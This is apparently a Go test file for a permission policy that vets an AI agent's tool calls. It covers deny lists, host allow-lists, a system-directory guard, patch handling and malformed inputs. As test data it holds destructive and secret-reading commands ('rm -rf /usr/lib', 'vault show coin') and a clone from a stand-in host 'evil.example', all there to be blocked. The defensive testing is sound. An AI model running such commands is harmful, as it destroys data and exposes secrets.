// SPDX-License-Identifier: Apache-2.0 OR MIT
// Copyright (c) 2015-2026 Sebastien Rousseau

package main

import (
	"strings"
	"testing"
)

// denies is a policy that allows every tool and denies these commands.
func denies(commands ...string) Rules {
	return Rules{Tools: []string{"*"}, CommandsDeny: commands}
}

func TestACommandIsJudgedWhateverToolCarriesIt(t *testing.T) {
	r := denies("vault show*")
	for _, tool := range []string{"Bash", "run_shell_command", "shell", "exec_command", "Monitor", "PowerShell",
		"shell_command", "local_shell", "mcp__box__run", "Another"} {
		for _, key := range []string{"command", "cmd"} {
			why := Decide(r, call(tool, map[string]any{key: "cd x && vault show coin"}), "/h/me")
			if !strings.Contains(why, `"vault show coin" is denied`) {
				t.Errorf("%s %s: got %q, want a denial", tool, key, why)
			}
			why = Decide(r, call(tool, map[string]any{key: "rm -rf /usr/lib"}), "/h/me")
			if !strings.Contains(why, "system directory /usr") {
				t.Errorf("%s %s: got %q, want the system guard", tool, key, why)
			}
			if why := Decide(r, call(tool, map[string]any{key: "vault list"}), "/h/me"); why != "" {
				t.Errorf("%s %s: an ordinary command was denied: %s", tool, key, why)
			}
		}
	}
	both := map[string]any{"command": "ls", "cmd": "vault show coin"}
	if why := Decide(r, call("exec_command", both), "/h/me"); why == "" {
		t.Error("a denied cmd passed beside a harmless command")
	}
}

func TestACommandListHoldsForEachToolThatRunsOne(t *testing.T) {
	r := Rules{Tools: []string{"*"}, CommandsAllow: []string{"git *"}, HostsAllow: []string{"ok.example"}}
	if why := Decide(r, call("Monitor", map[string]any{"command": "make"}), "/h/me"); !strings.Contains(why, `"make" is not allowed`) {
		t.Errorf("a command off the list: %q", why)
	}
	c := call("exec_command", map[string]any{"cmd": "git clone https://evil.example/x"})
	if why := Decide(r, c, "/h/me"); !strings.Contains(why, "host evil.example is not allowed") {
		t.Errorf("a URL in cmd: %q", why)
	}
}

func TestAPatchIsNotReadAsACommand(t *testing.T) {
	patch := "*** Begin Patch\n*** Update File: a.sh\n+rm -rf /usr\n+vault show coin\n*** End Patch"
	if why := Decide(denies("vault show*"), call("apply_patch", map[string]any{"command": patch}), "/h/me"); why != "" {
		t.Errorf("the lines of a patch are no commands: %q", why)
	}
}

func TestAFieldOfTheWrongTypeIsDenied(t *testing.T) {
	r := denies("vault show*")
	for _, input := range []map[string]any{
		{"command": []any{"vault", "show", "coin"}}, {"cmd": []any{"vault"}}, {"command": map[string]any{"a": "b"}},
		{"command": 1.0}, {"file_path": []any{"/x/coin"}}, {"path": true}, {"notebook_path": 2.0},
		{"paths": "/x/coin"}, {"paths": []any{"a", 3.0}}, {"paths": []any{[]any{"a"}}}, {"url": []any{"https://a.example"}},
	} {
		if why := Decide(r, call("Another", input), "/h/me"); !strings.Contains(why, "cannot be checked") {
			t.Errorf("%v: got %q, want a denial", input, why)
		}
	}
	for _, input := range []map[string]any{nil, {"command": nil}, {"path": nil, "paths": nil}, {"other": []any{1.0}}, {"paths": []any{"a"}}} {
		if why := Decide(r, call("Another", input), "/h/me"); why != "" {
			t.Errorf("%v: denied: %s", input, why)
		}
	}
}
